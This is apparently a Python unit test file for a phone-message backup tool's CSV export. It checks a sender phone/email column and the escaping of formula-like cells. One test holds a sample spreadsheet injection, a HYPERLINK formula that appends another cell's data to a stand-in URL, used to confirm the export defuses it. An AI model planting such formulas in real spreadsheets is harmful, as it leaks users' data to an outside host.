"""
Messages saved as a spreadsheet (CSV) say which number or email each message
came from (OE-305). The Sender column has the contact's name when there is
one, so the number used to be lost.

The engine gives it as sender_handle: the other person's handle, or this
phone's own address for a message I sent ("" when the backup doesn't say).
A cell that starts with + gets a ' in front, as every cell that could be a
formula does in every save, so a spreadsheet keeps "+15035550107" as text
instead of turning it into the number 15035550107.
"""

import csv
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from messages import MessageExtractor  # noqa: E402

KARIN, ME = "+15035550107", "+15035550100"


def _msg(message_id, text, *, sender="Karin Lindqvist", from_me=False, handle=None):
    msg = {
        "message_id": message_id,
        "date": f"2024-07-05T16:1{message_id}:09+00:00",
        "text": text,
        "message_type": "text",
        "event_text": None,
        "is_from_me": from_me,
        "sender": "me" if from_me else sender,
        "has_attachments": False,
        "attachments": [],
    }
    if handle is not None:
        msg["sender_handle"] = handle
    return msg


def _conversation():
    return [
        _msg(1, "Lunch at noon?", handle=KARIN),
        _msg(2, "Sure", from_me=True, handle=ME),
        # Sent from a phone whose backup doesn't say which of my addresses sent it
        _msg(3, "On my way", from_me=True, handle=""),
        _msg(4, "Here", sender="karin@example.com", handle="karin@example.com"),
        # An engine without sender_handle
        _msg(5, "Table by the window", sender="Theo"),
    ]


class TestSenderNumbers(unittest.TestCase):

    def setUp(self):
        self.ext = MessageExtractor.__new__(MessageExtractor)
        self.ext.local_tz = None
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.out = tmp.name

    @staticmethod
    def _rows(path):
        """The heading, then the rows oldest first: a save is newest first."""
        with open(path, encoding="utf-8-sig", newline="") as f:
            heading, *rows = csv.reader(f)
        return [heading, *rows[::-1]]

    def test_one_conversation(self):
        rows = self._rows(self.ext._export_csv(_conversation(), 1, self.out, "Karin Lindqvist")["file"])
        self.assertEqual(rows[0], ["Date", "Sender", "Sender Phone/Email", "Text", "Is From Me", "Has Attachments"])
        self.assertEqual([r[1:5] for r in rows[1:]], [
            ["Karin Lindqvist", "'" + KARIN, "Lunch at noon?", "False"],
            ["me", "'" + ME, "Sure", "True"],
            ["me", "", "On my way", "True"],
            ["karin@example.com", "karin@example.com", "Here", "False"],
            ["Theo", "", "Table by the window", "False"],
        ])

    def test_several_conversations_merged(self):
        messages = [{**m, "_conversation": "Karin Lindqvist"} for m in _conversation()]
        rows = self._rows(self.ext._export_merged_csv(messages, self.out)["files"][0])
        self.assertEqual(rows[0], ["Date", "Conversation", "Direction", "Sender", "Sender Phone/Email", "Text",
                                   "Is From Me", "Has Attachments"])
        self.assertEqual([r[2:6] for r in rows[1:3]], [
            ["Received", "Karin Lindqvist", "'" + KARIN, "Lunch at noon?"],
            ["Sent", "me", "'" + ME, "Sure"],
        ])

    def test_saving_through_export_conversations(self):
        """The whole save, as the app asks for it: get_messages pages feed the CSV."""
        messages = _conversation()
        self.ext.get_messages = lambda backup, chat_id, contacts, offset=0, limit=500, **kw: {
            "messages": messages if offset == 0 else [], "total": len(messages),
        }
        for mode, column in (("separate", 2), ("merged", 4)):
            with self.subTest(mode=mode):
                result = self.ext.export_conversations(object(), [1], {1: "Karin Lindqvist"}, {}, "csv",
                                                       self.out, mode=mode)
                rows = self._rows(result["files"][0])
                self.assertEqual([r[column] for r in rows[1:]],
                                 ["'" + KARIN, "'" + ME, "", "karin@example.com", ""])

    def test_cells_never_become_formulas(self):
        """Anyone can text "=HYPERLINK(...)": Excel and LibreOffice must show it as text."""
        formula = '=HYPERLINK("https://example.invalid/?"&B2,"Open")'
        messages = [
            _msg(1, formula, sender="+1 555 0100", handle="+15550100"),
            _msg(2, "-5 degrees out", sender="@karin", handle=KARIN),
            _msg(3, "a = b, no formula", handle=KARIN),
        ]
        rows = self._rows(self.ext._export_csv(messages, 1, self.out, "Karin")["file"])
        self.assertEqual(rows[1][1:4], ["'+1 555 0100", "'+15550100", "'" + formula])
        self.assertEqual(rows[2][1:4], ["'@karin", "'" + KARIN, "'-5 degrees out"])
        self.assertEqual(rows[3][3], "a = b, no formula")
        self.assertEqual(rows[1][0][:4], "2024")  # dates and the rest as they were
        merged = self._rows(self.ext._export_merged_csv(
            [{**m, "_conversation": "=Team"} for m in messages], self.out)["files"][0])
        self.assertEqual(merged[1][1:6], ["'=Team", "Received", "'+1 555 0100", "'+15550100", "'" + formula])


if __name__ == "__main__":
    unittest.main()
